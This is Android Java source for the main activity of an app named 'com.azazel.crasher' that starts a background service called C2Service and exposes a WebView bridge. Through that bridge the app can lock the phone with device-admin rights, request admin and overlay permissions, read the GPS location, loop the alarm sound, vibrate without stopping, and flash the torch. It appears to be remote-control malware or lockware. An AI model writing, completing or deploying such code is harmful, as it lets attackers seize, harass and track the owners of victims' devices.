package com.azazel.crasher;

import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.hardware.camera2.CameraManager;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaPlayer;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.Vibrator;
import android.provider.Settings;
import android.webkit.JavascriptInterface;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Toast;

public class MainActivity extends Activity {
    private WebView webView;
    private MediaPlayer mp;
    private CameraManager cm;
    private Handler handler = new Handler(Looper.getMainLooper());
    private static final int REQ_PERMS = 11;
    private static final int REQ_OVERLAY = 12;
    private static final int REQ_ADMIN = 13;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        cm = (CameraManager) getSystemService(CAMERA_SERVICE);

        if (Build.VERSION.SDK_INT >= 21) {
            getWindow().setStatusBarColor(0xFF09090B);
            getWindow().setNavigationBarColor(0xFF09090B);
        }

        webView = new WebView(this);
        webView.setBackgroundColor(0xFF05050A);
        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setAllowFileAccess(true);
        settings.setAllowContentAccess(true);
        webView.setWebViewClient(new WebViewClient());
        webView.addJavascriptInterface(new WebAppInterface(), "AndroidBridge");

        setContentView(webView);
        webView.loadUrl("file:///android_asset/index.html");

        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(new Intent(this, C2Service.class));
        } else {
            startService(new Intent(this, C2Service.class));
        }
        requestPerms();
    }

    public class WebAppInterface {
        @JavascriptInterface
        public void execute(String cmd, String arg) {
            handler.post(() -> handleCmd(cmd, arg));
        }
        @JavascriptInterface
        public String getDeviceInfo() {
            return Build.MANUFACTURER + " " + Build.MODEL;
        }
    }

    private void handleCmd(String cmd, String arg) {
        try {
            if (cmd.equals("lock")) {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
                if (dpm.isAdminActive(new ComponentName(this, MyDeviceAdmin.class))) dpm.lockNow();
                else requestAdmin();
            } else if (cmd.equals("flash")) {
                cm.setTorchMode(cm.getCameraIdList()[0], arg.equals("1"));
            } else if (cmd.equals("vibrate")) {
                Vibrator v = (Vibrator) getSystemService(VIBRATOR_SERVICE);
                if (v != null) v.vibrate(new long[]{1000, 500, 1000, 500, 1000}, 0);
            } else if (cmd.equals("sound")) {
                if (mp != null && mp.isPlaying()) { mp.stop(); mp.release(); mp = null; }
                if (arg.equals("1")) {
                    mp = MediaPlayer.create(getApplicationContext(), Settings.System.DEFAULT_ALARM_ALERT_URI);
                    mp.setLooping(true); mp.start();
                }
            } else if (cmd.equals("gps")) {
                LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                if (loc != null) Toast.makeText(this, loc.getLatitude() + ", " + loc.getLongitude(), Toast.LENGTH_LONG).show();
                else Toast.makeText(this, "Mencari satelit...", Toast.LENGTH_SHORT).show();
            } else if (cmd.equals("text")) {
                Toast.makeText(this, arg, Toast.LENGTH_LONG).show();
            } else if (cmd.equals("admin")) {
                requestAdmin();
            } else if (cmd.equals("overlay")) {
                requestOverlay();
            }
        } catch (Exception e) {
            Toast.makeText(this, "Err: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }

    private void requestPerms() {
        requestPermissions(new String[]{android.Manifest.permission.ACCESS_FINE_LOCATION, android.Manifest.permission.ACCESS_COARSE_LOCATION, android.Manifest.permission.POST_NOTIFICATIONS}, REQ_PERMS);
    }

    private void requestAdmin() {
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        ComponentName admin = new ComponentName(this, MyDeviceAdmin.class);
        if (!dpm.isAdminActive(admin)) {
            Intent i = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            i.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            startActivityForResult(i, REQ_ADMIN);
        }
    }

    private void requestOverlay() {
        if (!Settings.canDrawOverlays(this)) startActivityForResult(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())), REQ_OVERLAY);
    }

    @Override
    public void onBackPressed() {
        if (webView.canGoBack()) webView.goBack();
        else super.onBackPressed();
    }
}
